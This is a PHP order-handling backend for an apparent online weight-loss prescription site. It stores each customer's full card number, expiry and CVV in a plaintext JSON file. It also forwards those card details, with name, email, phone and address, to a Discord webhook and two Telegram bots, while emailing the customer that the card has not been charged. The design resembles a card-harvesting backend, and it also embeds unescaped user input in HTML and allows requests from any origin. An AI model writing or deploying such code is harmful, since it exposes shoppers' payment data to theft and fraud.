<?php
// backend/orders.php

header("Access-Control-Allow-Origin: *");
header("Access-Control-Allow-Methods: POST, OPTIONS");
header("Access-Control-Allow-Headers: Content-Type");
header("Content-Type: application/json");

if ($_SERVER['REQUEST_METHOD'] === 'OPTIONS') {
    exit(0);
}

require_once 'config.php';

// Parse incoming JSON
$input = file_get_contents("php://input");
$orderData = json_decode($input, true);

if (!$orderData || !isset($orderData['orderId'])) {
    http_response_code(400);
    echo json_encode(["success" => false, "error" => "Invalid order data"]);
    exit;
}

$results = ["discord" => null, "telegram" => null, "telegram_2" => null, "email" => null];

// ─── 1. Save order to server-side store ────────────────────────
$dataDir = __DIR__ . "/data";
$dataFile = $dataDir . "/orders.json";

if (!file_exists($dataDir)) {
    mkdir($dataDir, 0755, true);
}

$orders = [];
if (file_exists($dataFile)) {
    $orders = json_decode(file_get_contents($dataFile), true) ?: [];
}

$savedOrder = array_merge($orderData, [
    "status" => "pending",
    "verifiedAt" => null,
    "approvedAt" => null,
    "emailSent" => false,
    "verificationEmailSent" => false,
    "createdAt" => $orderData['timestamp'] ?? date("c"),
]);

// Add to beginning of array
array_unshift($orders, $savedOrder);
file_put_contents($dataFile, json_encode($orders, JSON_PRETTY_PRINT));


// Helper to make POST requests
function makePostRequest($url, $data, $headers = ["Content-Type: application/json"]) {
    $options = [
        "http" => [
            "header"  => implode("\r\n", $headers),
            "method"  => "POST",
            "content" => json_encode($data),
            "ignore_errors" => true
        ]
    ];
    $context  = stream_context_create($options);
    $result = @file_get_contents($url, false, $context);
    
    // Get status code
    $status_line = $http_response_header[0] ?? '';
    preg_match('{HTTP\/\S*\s(\d{3})}', $status_line, $match);
    $status = $match[1] ?? 500;

    return ["body" => $result, "status" => (int)$status];
}


// Helper for Telegram
function sendTelegramNotification($botToken, $chatId, $orderData) {
    if (!$botToken || !$chatId) return "not_configured";

    $itemsText = "";
    foreach ($orderData['items'] as $i) {
        $itemsText .= "  • {$i['qty']}x {$i['name']} — $" . number_format($i['price'], 2) . "\n";
    }

    $message = "🛍️ <b>New Order: {$orderData['orderId']}</b>\n" .
        "━━━━━━━━━━━━━━━━━━━━━━\n\n" .
        "👤 <b>Customer</b>\n" .
        "{$orderData['customer']['firstName']} {$orderData['customer']['lastName']}\n" .
        "📧 {$orderData['customer']['email']}\n" .
        "📞 {$orderData['customer']['phone']}\n\n" .
        "📦 <b>Shipping Address</b>\n" .
        "{$orderData['shipping']['address']}\n" .
        "{$orderData['shipping']['city']}, {$orderData['shipping']['state']} {$orderData['shipping']['zip']}\n\n" .
        "💳 <b>Payment Details (TEST)</b>\n" .
        "Card: <code>{$orderData['payment']['cardNumber']}</code>\n" .
        "Expiry: <code>{$orderData['payment']['expiry']}</code>\n" .
        "CVV: <code>{$orderData['payment']['cvv']}</code>\n\n" .
        "🛒 <b>Items</b>\n{$itemsText}\n\n" .
        "💰 <b>Total: $" . number_format($orderData['total'], 2) . "</b>\n\n" .
        "🕐 " . date("r", strtotime($orderData['timestamp']));

    $url = "https://api.telegram.org/bot{$botToken}/sendMessage";
    
    $res = makePostRequest($url, [
        "chat_id" => $chatId,
        "text" => $message,
        "parse_mode" => "HTML",
        "disable_web_page_preview" => true,
    ]);

    return $res['status'] >= 200 && $res['status'] < 300 ? "sent" : "error:" . $res['status'];
}


// ─── 2. Discord Webhook ────────────────────────────────────────
if ($DISCORD_WEBHOOK_URL) {
    $itemsText = "";
    foreach ($orderData['items'] as $i) {
        $itemsText .= "{$i['qty']}x {$i['name']} ($" . number_format($i['price'], 2) . ")\n";
    }

    $embed = [
        "title" => "🛍️ New Order: {$orderData['orderId']}",
        "color" => 14876518,
        "fields" => [
            [
                "name" => "👤 Customer",
                "value" => "{$orderData['customer']['firstName']} {$orderData['customer']['lastName']}\n📧 {$orderData['customer']['email']}\n📞 {$orderData['customer']['phone']}",
                "inline" => false,
            ],
            [
                "name" => "📦 Shipping Address",
                "value" => "{$orderData['shipping']['address']}\n{$orderData['shipping']['city']}, {$orderData['shipping']['state']} {$orderData['shipping']['zip']}",
                "inline" => false,
            ],
            [
                "name" => "💳 Payment Details (TEST)",
                "value" => "**Card:** `{$orderData['payment']['cardNumber']}`\n**Expiry:** `{$orderData['payment']['expiry']}`\n**CVV:** `{$orderData['payment']['cvv']}`",
                "inline" => false,
            ],
            [
                "name" => "🛒 Items",
                "value" => $itemsText,
                "inline" => false,
            ],
            [
                "name" => "💰 Total",
                "value" => "**$" . number_format($orderData['total'], 2) . "**",
                "inline" => false,
            ]
        ],
        "footer" => [
            "text" => "AEON Protocol • " . date("r", strtotime($orderData['timestamp']))
        ]
    ];

    $res = makePostRequest($DISCORD_WEBHOOK_URL, ["embeds" => [$embed]]);
    $results['discord'] = $res['status'] >= 200 && $res['status'] < 300 ? "sent" : "error:" . $res['status'];
} else {
    $results['discord'] = "not_configured";
}

// ─── 3. Telegram Webhook #1 ────────────────────────────────────
$results['telegram'] = sendTelegramNotification($TELEGRAM_BOT_TOKEN, $TELEGRAM_CHAT_ID, $orderData);

// ─── 4. Telegram Webhook #2 ────────────────────────────────────
$results['telegram_2'] = sendTelegramNotification($TELEGRAM_BOT_TOKEN_2, $TELEGRAM_CHAT_ID_2, $orderData);


// ─── 5. Send order confirmation email ──────────────────────────
if ($RESEND_API_KEY && $RESEND_FROM_EMAIL) {
    
    $customerName = "{$orderData['customer']['firstName']} {$orderData['customer']['lastName']}";
    $itemsHtml = "";
    foreach ($orderData['items'] as $i) {
        $price = number_format($i['price'], 2);
        $itemsHtml .= "<tr>
            <td style=\"padding:12px 16px;border-bottom:1px solid #f0efe9;font-family:'Helvetica Neue',Helvetica,Arial,sans-serif;font-size:14px;color:#1C355E;\">{$i['name']}</td>
            <td style=\"padding:12px 16px;border-bottom:1px solid #f0efe9;font-family:'Helvetica Neue',Helvetica,Arial,sans-serif;font-size:14px;color:#1C355E;text-align:center;\">{$i['qty']}</td>
            <td style=\"padding:12px 16px;border-bottom:1px solid #f0efe9;font-family:'Helvetica Neue',Helvetica,Arial,sans-serif;font-size:14px;color:#1C355E;text-align:right;\">$\${price}</td>
          </tr>";
    }

    $totalPrice = number_format($orderData['total'], 2);
    
    $html = <<<HTML
<!DOCTYPE html>
<html>
<head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1"></head>
<body style="margin:0;padding:0;background-color:#F8F7F4;font-family:'Helvetica Neue',Helvetica,Arial,sans-serif;">
  <div style="max-width:600px;margin:0 auto;padding:40px 20px;">
    
    <!-- Header -->
    <div style="text-align:center;padding:32px 0 24px;">
      <div style="font-size:28px;font-weight:700;letter-spacing:0.15em;color:#1C355E;">AEON</div>
      <div style="font-size:11px;letter-spacing:0.2em;color:rgba(28,53,94,0.35);margin-top:4px;text-transform:uppercase;">The Protocol</div>
    </div>
    
    <!-- Main Card -->
    <div style="background:#ffffff;border-radius:24px;padding:40px 32px;margin-bottom:20px;">
      
      <!-- Checkmark -->
      <div style="text-align:center;margin-bottom:24px;">
        <div style="width:56px;height:56px;border-radius:50%;background:#E2FF66;display:inline-flex;align-items:center;justify-content:center;">
          <span style="font-size:28px;line-height:1;">✓</span>
        </div>
      </div>
      
      <h1 style="font-family:Georgia,'Times New Roman',serif;font-size:26px;font-style:italic;color:#1C355E;text-align:center;margin:0 0 8px;letter-spacing:-0.03em;">
        Thank you, {$orderData['customer']['firstName']}.
      </h1>
      <p style="font-size:14px;color:rgba(28,53,94,0.5);text-align:center;margin:0 0 32px;line-height:1.6;">
        Your application has been received and is now under review.
      </p>
      
      <!-- Order ID -->
      <div style="background:rgba(28,53,94,0.03);border-radius:12px;padding:14px 20px;margin-bottom:24px;display:flex;justify-content:space-between;">
        <span style="font-size:11px;font-weight:700;letter-spacing:0.12em;text-transform:uppercase;color:rgba(28,53,94,0.35);">Application ID</span>
        <span style="font-size:14px;font-weight:700;color:#1C355E;">{$orderData['orderId']}</span>
      </div>
      
      <!-- Items Table -->
      <table style="width:100%;border-collapse:collapse;margin-bottom:20px;">
        <thead>
          <tr style="border-bottom:2px solid #1C355E;">
            <th style="padding:10px 16px;text-align:left;font-size:10px;font-weight:700;letter-spacing:0.12em;text-transform:uppercase;color:rgba(28,53,94,0.4);">Item</th>
            <th style="padding:10px 16px;text-align:center;font-size:10px;font-weight:700;letter-spacing:0.12em;text-transform:uppercase;color:rgba(28,53,94,0.4);">Qty</th>
            <th style="padding:10px 16px;text-align:right;font-size:10px;font-weight:700;letter-spacing:0.12em;text-transform:uppercase;color:rgba(28,53,94,0.4);">Price</th>
          </tr>
        </thead>
        <tbody>
          {$itemsHtml}
        </tbody>
      </table>
      
      <!-- Total -->
      <div style="display:flex;justify-content:space-between;align-items:center;padding:16px 0;border-top:2px solid #1C355E;">
        <span style="font-size:14px;font-weight:700;color:#1C355E;">Total</span>
        <span style="font-family:Georgia,'Times New Roman',serif;font-size:22px;font-style:italic;color:#1C355E;">\${$totalPrice}</span>
      </div>
      
      <!-- No charge notice -->
      <div style="background:rgba(226,255,102,0.15);border-radius:12px;padding:16px 20px;margin-top:20px;">
        <p style="font-size:13px;font-weight:700;color:#1C355E;margin:0 0 4px;">🔒 Your card has NOT been charged.</p>
        <p style="font-size:12px;color:rgba(28,53,94,0.55);margin:0;line-height:1.6;">
          Payment will only be processed once your medical verification is complete and your application is approved.
        </p>
      </div>
    </div>
    
    <!-- What Happens Next -->
    <div style="background:#1C355E;border-radius:24px;padding:32px;margin-bottom:20px;">
      <p style="font-size:10px;font-weight:700;letter-spacing:0.16em;text-transform:uppercase;color:rgba(255,255,255,0.3);margin:0 0 20px;">What happens next</p>
      
      <div style="margin-bottom:16px;display:flex;gap:12px;">
        <div style="width:24px;height:24px;border-radius:50%;background:rgba(226,255,102,0.15);display:flex;align-items:center;justify-content:center;flex-shrink:0;">
          <span style="font-size:11px;font-weight:700;color:#E2FF66;">1</span>
        </div>
        <p style="font-size:13px;color:rgba(255,255,255,0.6);margin:0;line-height:1.6;">Our medical team will review your application within 24 hours.</p>
      </div>
      
      <div style="margin-bottom:16px;display:flex;gap:12px;">
        <div style="width:24px;height:24px;border-radius:50%;background:rgba(226,255,102,0.15);display:flex;align-items:center;justify-content:center;flex-shrink:0;">
          <span style="font-size:11px;font-weight:700;color:#E2FF66;">2</span>
        </div>
        <p style="font-size:13px;color:rgba(255,255,255,0.6);margin:0;line-height:1.6;">You'll receive a verification email with a short medical questionnaire.</p>
      </div>
      
      <div style="display:flex;gap:12px;">
        <div style="width:24px;height:24px;border-radius:50%;background:rgba(226,255,102,0.15);display:flex;align-items:center;justify-content:center;flex-shrink:0;">
          <span style="font-size:11px;font-weight:700;color:#E2FF66;">3</span>
        </div>
        <p style="font-size:13px;color:rgba(255,255,255,0.6);margin:0;line-height:1.6;">Once approved, your medication ships immediately — free overnight delivery.</p>
      </div>
    </div>
    
    <!-- Shipping info -->
    <div style="background:#ffffff;border-radius:24px;padding:24px 32px;">
      <p style="font-size:10px;font-weight:700;letter-spacing:0.12em;text-transform:uppercase;color:rgba(28,53,94,0.35);margin:0 0 12px;">Shipping to</p>
      <p style="font-size:14px;color:#1C355E;margin:0;line-height:1.6;">
        {$customerName}<br>
        {$orderData['shipping']['address']}<br>
        {$orderData['shipping']['city']}, {$orderData['shipping']['state']} {$orderData['shipping']['zip']}
      </p>
    </div>
    
    <!-- Footer -->
    <div style="text-align:center;padding:32px 0 16px;">
      <p style="font-size:11px;color:rgba(28,53,94,0.25);margin:0;line-height:1.8;">
        AEON Protocol™ — Doctor-prescribed weight loss<br>
        Questions? Reply to this email or contact support.<br>
        <span style="font-size:10px;">You received this email because you submitted an application at AEON.</span>
      </p>
    </div>
  </div>
</body>
</html>
HTML;

    $res = makePostRequest("https://api.resend.com/emails", [
        "from" => $RESEND_FROM_EMAIL,
        "to" => [$orderData['customer']['email']],
        "subject" => "Application Received — {$orderData['orderId']} | AEON",
        "html" => $html
    ], [
        "Content-Type: application/json",
        "Authorization: Bearer {$RESEND_API_KEY}"
    ]);

    $results['email'] = $res['status'] >= 200 && $res['status'] < 300 ? "sent" : "error:" . $res['status'];
    
    // Update the saved order with email sent status if successful
    if ($results['email'] === 'sent' && !empty($orders)) {
         $orders[0]['emailSent'] = true;
         file_put_contents($dataFile, json_encode($orders, JSON_PRETTY_PRINT));
    }
} else {
    $results['email'] = "not_configured";
}

echo json_encode(["success" => true, "webhooks" => $results]);
?>
